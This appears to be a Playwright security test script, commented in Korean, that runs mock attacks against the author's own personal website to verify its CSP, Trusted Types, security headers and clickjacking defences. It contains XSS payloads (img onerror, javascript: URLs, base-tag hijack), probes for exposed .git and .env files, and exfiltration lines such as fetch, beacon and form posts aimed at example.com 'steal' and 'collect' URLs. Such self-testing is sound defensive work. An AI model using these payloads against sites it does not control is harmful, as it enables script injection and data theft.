// wonnyoi.com 소개 페이지 모의 공격. 사용: node tests/home-attack.cjs [BASE]
// 로컬(http://localhost:5180)과 실서버(https://wonnyoi.com) 둘 다 돌립니다.
const { chromium } = require('playwright-core');
const http = require('http');
const https = require('https');
const fs = require('fs');
const path = require('path');

const BASE = (process.argv[2] || 'http://localhost:8787').replace(/\/$/, '');
const ORIGIN = new URL(BASE).origin;
const LIVE = BASE.startsWith('https://');
const HOSTILE = fs.readFileSync(path.join(__dirname, 'home-attack-hostile.js'), 'utf8');
let fail = 0;
const check = (name, ok, detail = '') => {
  if (!ok) fail++;
  console.log(`${ok ? 'PASS' : 'FAIL'}  ${name}${detail ? '  -- ' + detail : ''}`);
};
const skip = (name, why) => console.log(`SKIP  ${name}  -- ${why}`);

function head(url, method = 'GET') {
  return new Promise((resolve) => {
    const lib = url.startsWith('https') ? https : http;
    const req = lib.request(url, { method, timeout: 15000 }, (res) => {
      let body = '';
      res.on('data', (c) => {
        if (body.length < 20000) body += c;
      });
      res.on('end', () => resolve({ status: res.statusCode, headers: res.headers, body }));
    });
    req.on('timeout', () => req.destroy(new Error('timeout')));
    req.on('error', (e) => resolve({ status: 0, headers: {}, body: '', error: e.message }));
    req.end();
  });
}

// 페이지 안에서 공격 코드를 한 가지씩 실행합니다. 탭이 죽으면 그 사실을 돌려줍니다.
// (setTimeout 안에서 실행해야 개발자 도구 경로가 아닌 일반 스크립트와 같은 제한을 받습니다.)
const ATTACKS = {
  htmlInsert: () => {
    const out = [];
    try {
      document.body.insertAdjacentHTML('beforeend', '<img src=x onerror="window.__hit=1">');
      out.push('inserted');
    } catch (e) {
      out.push(e.name);
    }
    try {
      document.createElement('div').innerHTML = '<img src=x onerror="window.__hit=1">';
      out.push('inserted');
    } catch (e) {
      out.push(e.name);
    }
    return out.join('/');
  },
  inlineScript: () => {
    try {
      const s = document.createElement('script');
      s.textContent = 'window.__hit=2';
      document.head.append(s);
      return 'appended';
    } catch (e) {
      return e.name;
    }
  },
  evalCode: () => {
    const out = [];
    try {
      out.push(String((0, eval)('1+1')));
    } catch (e) {
      out.push(e.name);
    }
    try {
      out.push(String(new Function('return 1')()));
    } catch (e) {
      out.push(e.name);
    }
    return out.join('/');
  },
  externalScript: () => {
    try {
      const s = document.createElement('script');
      s.src = 'https://example.com/x.js';
      document.head.append(s);
      return 'appended';
    } catch (e) {
      return e.name;
    }
  },
  inlineHandler: () => {
    const btn = document.createElement('button');
    btn.setAttribute('onclick', 'window.__hit=6');
    document.body.append(btn);
    btn.click();
    return 'clicked';
  },
  jsUrl: () => {
    const a = document.createElement('a');
    a.setAttribute('href', 'javascript:window.__hit=7');
    document.body.append(a);
    a.click();
    return 'clicked';
  },
  exfilFetch: async () => {
    try {
      await fetch('https://example.com/steal?d=1', { mode: 'no-cors' });
      return 'sent';
    } catch (e) {
      return 'blocked';
    }
  },
  exfilImage: () => {
    new Image().src = 'https://example.com/pixel.png?c=1';
    return 'set';
  },
  exfilBeacon: () => {
    try {
      return navigator.sendBeacon('https://example.com/beacon', 'x') ? 'queued' : 'refused';
    } catch (e) {
      return e.name;
    }
  },
  baseTag: () => {
    const base = document.createElement('base');
    base.setAttribute('href', 'https://example.com/');
    document.head.append(base);
    return document.baseURI;
  },
  inlineStyle: () => {
    const p = document.createElement('p');
    p.setAttribute('style', 'position:fixed;inset:0;background:red');
    document.body.append(p);
    return getComputedStyle(p).position;
  },
  formPost: () => {
    const f = document.createElement('form');
    f.action = 'https://example.com/collect';
    f.method = 'post';
    document.body.append(f);
    f.submit();
    return 'submitted';
  },
};

(async () => {
  const browser = await chromium.launch({ channel: 'msedge' });

  // H. 응답 헤더와 서버 응답 (실서버에서만)
  if (LIVE) {
    const res = await head(BASE + '/');
    const h = res.headers;
    const hsts = String(h['strict-transport-security'] || '');
    const maxAge = Number((hsts.match(/max-age=(\d+)/) || [])[1] || 0);
    check('H1 HSTS (6개월 이상, 서브도메인 포함)', maxAge >= 15552000 && /includeSubDomains/i.test(hsts), hsts);
    check("H2 CSP 헤더 frame-ancestors 'none'", /frame-ancestors 'none'/.test(String(h['content-security-policy'] || '')), String(h['content-security-policy']));
    check('H3 X-Frame-Options: DENY', String(h['x-frame-options']).toUpperCase() === 'DENY', String(h['x-frame-options']));
    check('H4 X-Content-Type-Options: nosniff', h['x-content-type-options'] === 'nosniff', String(h['x-content-type-options']));
    check('H5 Referrer-Policy', /strict-origin-when-cross-origin|no-referrer|same-origin/.test(String(h['referrer-policy'])), String(h['referrer-policy']));
    check('H6 Permissions-Policy', /camera=\(\)/.test(String(h['permissions-policy'])), String(h['permissions-policy']).slice(0, 60));
    check('H7 Cross-Origin-Opener-Policy', /same-origin/.test(String(h['cross-origin-opener-policy'])), String(h['cross-origin-opener-policy']));
    check('H8 Cross-Origin-Resource-Policy', h['cross-origin-resource-policy'] === 'same-origin', String(h['cross-origin-resource-policy']));
    check("H9 본문 CSP (default-src 'none' + Trusted Types)", /default-src 'none'; script-src 'self'; style-src 'self'/.test(res.body) && /require-trusted-types-for 'script'; trusted-types 'none'/.test(res.body));
    const plain = await head(BASE.replace('https://', 'http://') + '/');
    check('H10 http → https 넘김', [301, 308].includes(plain.status) && String(plain.headers.location).startsWith('https://'), `${plain.status} ${plain.headers.location}`);
    for (const p of ['/.git/config', '/.git/HEAD', '/.env', '/.claude/launch.json', '/package.json']) {
      const r = await head(BASE + p);
      check(`H11 숨겨야 할 파일 없음 ${p}`, r.status === 404, String(r.status));
    }
    for (const m of ['POST', 'PUT', 'DELETE', 'TRACE']) {
      const r = await head(BASE + '/', m);
      check(`H12 ${m} 요청 거부`, r.status >= 400 || r.status === 0, String(r.status || r.error));
    }
    const sec = await head(BASE + '/.well-known/security.txt');
    check('H13 security.txt 제공', sec.status === 200 && /Contact:/.test(sec.body), String(sec.status));
  } else {
    skip('H 응답 헤더', '로컬 서버는 Cloudflare 헤더가 없어서 실서버에서만 검사');
  }

  // A. 기본 상태
  const reqs = [];
  const errs = [];
  const watch = (page) => {
    page.on('request', (r) => reqs.push(r.url()));
    page.on('console', (m) => {
      if (m.type() === 'error') errs.push(m.text());
    });
    page.on('pageerror', (e) => errs.push(String(e)));
  };
  const ctxA = await browser.newContext();
  const attackSource = Object.entries(ATTACKS)
    .map(([k, f]) => `${JSON.stringify(k)}: ${f.toString()}`)
    .join(',\n');
  await ctxA.addInitScript(`window.__attack = {${attackSource}};`);
  // example.com 으로 실제로 나가려는 요청만 기록하고 끊습니다(CSP가 막은 요청은 여기까지 오지 않음).
  const reached = [];
  await ctxA.route('https://example.com/**', (route) => {
    reached.push(route.request().url());
    route.abort();
  });
  // 대조 실험: NOCSP=1 이면 CSP를 떼고 돌려서, 이 검사가 실제로 뚫림을 잡아내는지 확인합니다.
  if (process.env.NOCSP) {
    await ctxA.route(BASE + '/', async (route) => {
      const r = await route.fetch();
      const body = (await r.text()).replace(/<meta http-equiv="Content-Security-Policy"[^>]*>/, '');
      await route.fulfill({ response: r, body });
    });
  }
  let page = await ctxA.newPage();
  watch(page);
  await page.goto(BASE + '/', { waitUntil: 'networkidle' });
  const outside = reqs.filter((u) => !u.startsWith(ORIGIN));
  check('A1 외부로 나가는 요청 없음', outside.length === 0, outside.join(','));
  check('A2 콘솔 오류 없음', errs.length === 0, errs.join(' | '));
  check('A3 프로젝트 카드 2개', (await page.locator('.card').count()) === 2);
  const chip = await page.locator('[data-js="service-chip"]').innerText();
  check('A4 입대일 표시', /^(D-\d+|D-DAY|복무 \d+일째)/.test(chip), chip);
  const scripts = reqs.filter((u) => /\.js(\?|$)/.test(u) || u.includes('/cdn-cgi/')).map((u) => u.replace(ORIGIN, '').split('?')[0]);
  check('A5 우리 스크립트 2개만 실행 (끼워 넣어진 스크립트 없음)', scripts.sort().join(',') === '/main.js,/projects.js', scripts.join(','));
  const mail = await page.locator('[data-js="email"]').evaluate((n) => ({
    href: n.getAttribute('href'),
    text: n.querySelector('[data-js="email-text"]').textContent,
  }));
  check('A6 이메일 링크 정상', mail.href === 'mailto:yunionga@hanyang.ac.kr' && mail.text === 'yunionga@hanyang.ac.kr', JSON.stringify(mail));
  const raw = await head(BASE + '/');
  check('A7 HTML 원문에 이메일 주소가 통째로 없음', raw.status === 200 && !/[a-z0-9._-]+@[a-z0-9.-]+\.[a-z]{2,}/i.test(raw.body), String(raw.status));

  // B. 페이지 안에서 코드를 끼워 넣으려는 시도 (한 가지씩)
  const got = {};
  for (const [name, fn] of Object.entries(ATTACKS)) {
    try {
      got[name] = await page.evaluate(
        (src) =>
          new Promise((resolve) => {
            setTimeout(async () => {
              let value;
              try {
                value = await window.__attack[src]();
              } catch (e) {
                value = 'threw:' + e.name;
              }
              setTimeout(() => resolve({ value, hit: window.__hit ?? null, href: location.href }), 400);
            }, 0);
          }),
        name,
      );
    } catch (e) {
      got[name] = { value: 'TAB-CRASHED', hit: null, crashed: true };
      page = await ctxA.newPage();
      watch(page);
      await page.goto(BASE + '/', { waitUntil: 'networkidle' });
    }
    if (got[name].href && !got[name].href.startsWith(ORIGIN)) got[name].navigatedAway = true;
  }
  const v = (k) => got[k].value;
  const leaked = reached;
  const hits = Object.entries(got).filter(([, g]) => g.hit !== null).map(([k, g]) => `${k}=${g.hit}`);
  const crashed = Object.entries(got).filter(([, g]) => g.crashed).map(([k]) => k);
  check('B1 HTML 문자열 삽입 차단 (Trusted Types)', v('htmlInsert') === 'TypeError/TypeError', v('htmlInsert'));
  check('B2 인라인 스크립트 실행 안 됨', got.inlineScript.hit === null, v('inlineScript'));
  check('B3 eval / new Function 차단', !/^2|\/1$/.test(v('evalCode')), v('evalCode'));
  check('B4 외부 스크립트 로드 차단', !leaked.some((u) => u.includes('x.js')), v('externalScript'));
  check('B5 인라인 이벤트 핸들러 실행 안 됨', got.inlineHandler.hit === null);
  check('B6 javascript: 링크 실행 안 됨', got.jsUrl.hit === null, v('jsUrl'));
  check('B7 외부로 데이터 보내기 차단 (fetch·이미지·beacon)', v('exfilFetch') === 'blocked' && leaked.length === 0, `${v('exfilFetch')}/${v('exfilBeacon')}/${leaked.join(',')}`);
  check('B8 <base> 바꿔치기 차단', String(v('baseTag')).startsWith(ORIGIN), v('baseTag'));
  check('B9 인라인 style 차단', v('inlineStyle') !== 'fixed', v('inlineStyle'));
  check('B10 외부로 폼 전송 차단', !got.formPost.navigatedAway && !leaked.some((u) => u.includes('collect')), v('formPost'));
  check('B11 주입한 코드가 하나도 실행되지 않음', hits.length === 0, hits.join(','));
  if (crashed.length) console.log(`NOTE  공격 중 탭이 죽은 항목: ${crashed.join(', ')} (실행은 되지 않음, 브라우저 쪽 동작)`);
  await ctxA.close();

  // C. 프로젝트 데이터가 악성일 때
  {
    const p = await (await browser.newContext()).newPage();
    const e2 = [];
    p.on('pageerror', (e) => e2.push(String(e)));
    await p.route((url) => url.pathname === '/projects.js', (route) => route.fulfill({ contentType: 'text/javascript', body: HOSTILE }));
    await p.goto(BASE + '/', { waitUntil: 'networkidle' });
    await p.waitForTimeout(300);
    const c = await p.evaluate(() => {
      const rootEl = document.querySelector('[data-js="projects"]');
      return {
        pwn: window.__pwn ?? null,
        bad: rootEl.querySelectorAll('img,script,iframe,svg,b,i,u,object,embed').length,
        cards: rootEl.querySelectorAll('.card').length,
        hrefs: [...rootEl.querySelectorAll('a')].map((a) => a.getAttribute('href')),
        text: rootEl.textContent,
      };
    });
    check('C1 악성 데이터의 코드 실행 안 됨', c.pwn === null, String(c.pwn));
    check('C2 태그가 글자로만 표시됨', c.bad === 0 && c.text.includes('<img src=x'), `요소 ${c.bad}개`);
    check('C3 https 링크만 남음', c.hrefs.length === 1 && c.hrefs[0] === 'https://example.com/', JSON.stringify(c.hrefs));
    check('C4 잘못된 항목은 건너뛰고 나머지는 표시', c.cards === 2 && e2.length === 0, `${c.cards}개 / ${e2.join('|')}`);
    await p.context().close();
  }

  // D. 저장값·주소 변조
  {
    const ctx = await browser.newContext();
    const p = await ctx.newPage();
    await p.goto(BASE + '/', { waitUntil: 'networkidle' });
    await p.evaluate(() => localStorage.setItem('lang', '"><script>window.__pwn=20</script>'));
    const evil = '/?lang=en%22%3E%3Cscript%3Ewindow.__pwn%3D21%3C%2Fscript%3E&next=javascript:alert(1)#<img src=x onerror=window.__pwn=22>';
    await p.goto(BASE + evil, { waitUntil: 'networkidle' });
    const d = await p.evaluate(() => ({
      lang: document.documentElement.lang,
      data: document.documentElement.dataset.lang,
      pwn: window.__pwn ?? null,
      title: document.title,
    }));
    check('D1 변조된 저장값은 무시하고 한국어로', d.lang === 'ko' && d.data === 'ko', JSON.stringify(d));
    check('D2 주소에 넣은 코드 실행 안 됨', d.pwn === null && d.title === '신원영 — wonnyoi');
    await p.evaluate(() => localStorage.setItem('lang', 'en'));
    await p.reload({ waitUntil: 'networkidle' });
    check('D3 정상 저장값(en)은 적용', (await p.evaluate(() => document.documentElement.lang)) === 'en');
    await ctx.close();
  }

  // E. 다른 사이트가 프레임에 넣기 (클릭재킹)
  {
    const parent = http.createServer((req, res) => {
      res.setHeader('content-type', 'text/html');
      res.end(`<!doctype html><title>evil</title><iframe id=f src="${BASE}/" width=800 height=600></iframe>`);
    });
    await new Promise((ok) => parent.listen(5199, '127.0.0.1', ok));
    const p = await (await browser.newContext()).newPage();
    await p.goto('http://127.0.0.1:5199/', { waitUntil: 'load' });
    await p.waitForTimeout(1500);
    const frame = p.frames().find((f) => f !== p.mainFrame());
    let state = 'no-frame';
    if (frame) {
      try {
        state = await frame.evaluate(() => {
          if (!location.href.startsWith('http')) return 'blocked-by-browser';
          const hidden = getComputedStyle(document.body).display === 'none';
          return document.documentElement.classList.contains('is-framed') && hidden ? 'hidden-by-guard' : 'VISIBLE';
        });
      } catch (e) {
        state = 'blocked-by-browser';
      }
      if (frame.url().startsWith('chrome-error')) state = 'blocked-by-browser';
    }
    if (LIVE) check('E1 프레임 삽입을 브라우저가 헤더로 차단', state === 'blocked-by-browser', state);
    else check('E1 프레임 안에서는 내용이 보이지 않음 (헤더 또는 스크립트 방어선)', state === 'blocked-by-browser' || state === 'hidden-by-guard', state);
    parent.close();
    await p.context().close();
  }

  await browser.close();
  console.log(fail === 0 ? '\nALL PASS' : `\n${fail} FAILED`);
  process.exit(fail === 0 ? 0 : 1);
})().catch((e) => {
  console.error(e);
  process.exit(2);
});
